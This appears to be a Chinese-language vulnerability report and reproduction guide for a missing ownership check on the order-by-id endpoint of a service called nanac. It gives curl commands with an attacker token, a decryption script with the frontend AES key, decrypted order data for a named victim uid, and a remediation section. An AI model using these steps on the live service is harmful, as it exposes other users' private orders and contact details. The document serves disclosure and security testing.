# nanac `GET /order/get/{id}` 缺订单归属校验（加密响应 ≠ 访问控制）

## 适用场景
Spring 后端返回 `content-encrypted: true` 的 AES-128-ECB 密文（密钥硬编码在前端 bundle），容易让人误以为“加密=安全”。判定访问控制要看**服务端是否比对资源归属**，而不是响应是否加密。

## 前置条件
- 目标可达；本机有代理时加 `--noproxy '*'`，Cloudflare 前置建议固定 `--http1.1`。
- 任意普通用户 Bearer accessToken（`/user/my` 回显 `admin=false` 即可）。
- 一个属于**其他用户**的订单 id（19 位雪花数字）。来源：`POST /order/all`、`/mintOrder/all` 等缺省 `query.userId` 的列表接口（响应 AES-128-ECB，解密后取 `id`），或前端历史/分享链接。
- 响应为 `"<hex>"` 形式的密文，AES-128-ECB key 从前端 bundle 现取（本目标实测 `6DF3AE10ADB6B41405DE92C1300CEA6A`；复现时以当次 bundle 为准，不要硬编码到工具）。

## 判定步骤（双账户差分）

### 1. 确认登录态与 uid
```bash
curl -sS --http1.1 --noproxy '*' -H "Authorization: Bearer $TC" \
     "https://$TARGET/user/my"
# 期望 200，id=调用者 uid，admin=false
```

### 2. 跨用户按 id 读
```bash
curl -sS --http1.1 --noproxy '*' -A "$UA" -D og.hdr -o og.bin \
     -H "Authorization: Bearer $ATTACKER_TOKEN" \
     "https://$TARGET/order/get/1569844650250866688"
# 期望 HTTP/2 200
# content-type: application/json;charset=UTF-8
# content-encrypted: true
# x-uid: <调用者 uid>          ← 这是调用者，不是数据归属
# body: "<hex 密文>"
```

### 3. 解密并核对归属
```python
import binascii
from Crypto.Cipher import AES

key = bytes.fromhex('6DF3AE10ADB6B41405DE92C1300CEA6A')  # 从前端 bundle 现取
ct  = open('og.bin', 'rb').read().strip().strip(b'"')
pt  = AES.new(key, AES.MODE_ECB).decrypt(binascii.unhexlify(ct))
print(pt.rstrip(b'\x00\x01\x02\x03\x04\x05\x06\x07\x08\t\n\x0b\x0c\r\x0e\x0f').decode())
```
实测可解出：
```json
{"id":"1569844650250866688","userId":"38632084","name":"Limited edition box",
 "type":"BLIND_BOX","status":"CANCELLED","price":0.099,"totalPrice":0.099,
 "payMethod":"USDT_TOKEN","transactionId":null,"winCollectionId":null,"assetId":null,
 "contactName":null,"contactPhone":null,"address":null,"hide":true,"opened":false}
```
调用者为 uid 38611687，`userId` 为 38632084 → 非归属方成功读取。

### 4. 阴性对照：列表接口是否也越权
```bash
curl -sS --http1.1 --noproxy '*' -X POST "https://$TARGET/order/all" \
  -H "Authorization: Bearer $ATTACKER_TOKEN" -H 'Content-Type: application/json' \
  -d '{"query":{"userId":"38632084"},"page":0,"size":20}'
# 实测 200 {"content":[],"totalElements":"0","empty":true}
# → 列表接口按会话用户过滤，缺陷只在“按 id 读”的接口
```

### 5. 归属方回读（排除“数据本来就公开”）
用受害者的 token 读同一 id，解密结果应与攻击者读到的**字节级一致** → 证明是他人私有数据。

## 泄露字段
`id / userId / name / type / status / price / totalPrice / payMethod / transactionId / winCollectionId / assetId / contactName / contactPhone / address / hide / opened`
→ 交易金额、支付方式与支付流水号、盲盒中奖藏品 id，以及收货联系人姓名/电话/地址（实物/卡牌订单落库后即为 PII）。

## 同类写接口
`POST /order/open?id=` 只认 query 参数（body JSON 报 `Required request parameter 'id'`），不比对 userId 也不校验状态；但只是把 `opened` 置 true，不写 assetId、不铸币、不动余额——**写接口访问控制验证要按“实际可写字段”定级，别把 200 当成果**。`/order/hide` 等同批订单接口建议一并排查：把 `/order/*` 下所有带 id 的接口用 B token 打 A 的对象，再回读验证。

## 坑 / 常见假阴性
- 响应头 `x-uid` 是**调用者** uid，不是数据归属，拿它当归属判据会误判。
- 19 位雪花 id 超出 Java Long 时返回 500 类型转换错误；用较小 id（如 1）测“不存在”语义才会静默 200——不存在的 id 返回 200 空体，**不可凭 200 判定命中**。
- Cloudflare 前置时偶发 HTTP 000，需 `--noproxy '*' --http1.1 --resolve host:443:<edge-ip>` 加重试。
- 解密失败先把编码搞清（hex 还是 base64），再确认是 AES-128-ECB 还是其它模式；key 必须从当次 bundle 取。
- 不要求管理员权限，普通用户 `admin=false` 即可复现，无需做权限边界提升测试。

## 定级与修复建议
本样本 `contactName/contactPhone/address/transactionId` 为 null，但字段随实物/卡牌订单落库，读到的仍是他人真实交易数据，定级 medium。修复：服务端按 `order.userId == 当前登录 uid` 做对象级归属校验，不存在的 id 返回 404 而非静默 200；AES 响应加密不能替代鉴权。